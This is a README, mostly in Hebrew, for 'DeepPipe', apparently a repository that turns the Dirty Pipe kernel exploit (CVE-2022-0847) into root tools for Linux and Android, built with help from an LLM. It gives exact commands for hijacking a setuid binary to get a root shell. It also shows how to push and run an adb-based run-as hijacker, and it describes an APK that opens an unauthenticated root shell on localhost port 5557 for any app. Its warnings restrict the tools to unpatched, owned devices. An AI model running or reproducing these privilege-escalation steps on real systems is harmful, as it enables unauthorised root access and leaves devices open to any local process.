# DeepPipe — Dirty Pipe (CVE-2022-0847) selfbuilt

> **שם הקוד: DeepPipe** — מחווה ל-**DeepSeek V4.1 Flash**, ה-LLM שעבד על הפיתוח:
> לקח את הסקריפט הראשוני של Dirty Pipe — שמוכיח את הבאג במערכת ההפעלה — והפך אותו
> לכלי שימושי שמעניק **su לכל אפליקציה** במכשיר. שם חלופי שהוצע (ונפסל): **SU-pernova**.

⚠️ **WARNING / אזהרה — קרא לפני שאתה מריץ.**
Research/educational PoCs for a **patched** kernel bug. They work ONLY on:
1) unpatched Linux kernels **5.8 – 5.16** (fixed since 5.16.11 / 5.15.25 / 5.10.102 and Android SPL April 2022), and
2) `runas-su`/APK additionally require a device that ships with **SELinux disabled/permissive** (budget Chinese devices, head units, TV boxes).
On anything else they do nothing. **Use only on devices you own.** Not related to FRP / account locks / bootloader unlocking.

## מה יש כאן

| תיקייה / קובץ | מה זה |
|---|---|
| `src/` | מקור C: `runas-su/` (stub + daemon + hijacker — שלנו), `dirtypipez.c` (blasty/EagleTube) |
| `app/` | פרויקט **Android APK** — כפתור אחד: "הקנה SU לכל אפליקציות" (למכשירי SELinux-off) |
| `build_runasu.py` | בניית הבינארים עם zig כצולב |
| `LICENSE` | GPL-2.0 (פרימיטיב Dirty Pipe: Kellermann; SUID-hijack: blasty) |

בינארים: ב-**Releases** בלבד (לא ב-git). תיעוד מלא ומנוע התאמה: ראה
[המאגר הראשי](https://github.com/unisocsu/nobootloader-root-toolkit) → `docs/dirty-pipe.md`.

## HASHS (אמת לפני הרצה!)

```
runas-su-aarch64-static
  492E61FBC2257630B73513D68774901C1FF9B5297575E058322C4AE662D93D5A
dirtypipe-fullroot-aarch64-static
  C18D1DC160A4D9576E3C268C4AA9446140D7509CAF6A2EB16F806E75ABFD4F41
dirtypipe-fullroot-x86_64-static
  1AB32882032389B9DAECF9A9A6132773ED2DF146B9F6A1C78D3C7ADE040F378D
ssrv-aarch64-static
  490F23143D7E4D8BC98C98C7D2BD5C6F1E8659DB98F3AAE3369165BF98CCCA6B
```

## שימוש

```bash
# לינוקס — root מלא (דורש בינאירי setuid, קרנל 5.8–5.16 לא מתוקן):
./dirtypipe-fullroot-x86_64-static /usr/bin/mount      # או -aarch64-
rm -f /tmp/sh

# אנדרואיד עם SELinux כבוי/permissive — su לכל אפליקציה:
adb push runas-su-aarch64-static /data/local/tmp/
adb shell chmod 755 /data/local/tmp/runas-su-aarch64-static
adb shell /data/local/tmp/runas-su-aarch64-static /system/bin/run-as 5557
adb shell /data/local/tmp/runas-su-aarch64-static --client 5557   # root shell
```

או פשוט: **התקן את ה-APK** (עמוד Releases) → כפתור אחד → כל אפליקציה מתחברת ל-`127.0.0.1:5557`.

## מגבלות (אל תדלג)

- **לא על SELinux enforcing** — domain `runas` חסום ל-`setenforce`; אין R/W קרנל מ-Dirty Pipe.
- **לא על קרנל < 5.8** או מתוקן.
- **זמני** — אחרי reboot הכול נעלם.
- `127.0.0.1:5557` = root shell לכל מי שמתחבר — נקה אחרי בדיקה (`killall ssrv` / reboot).
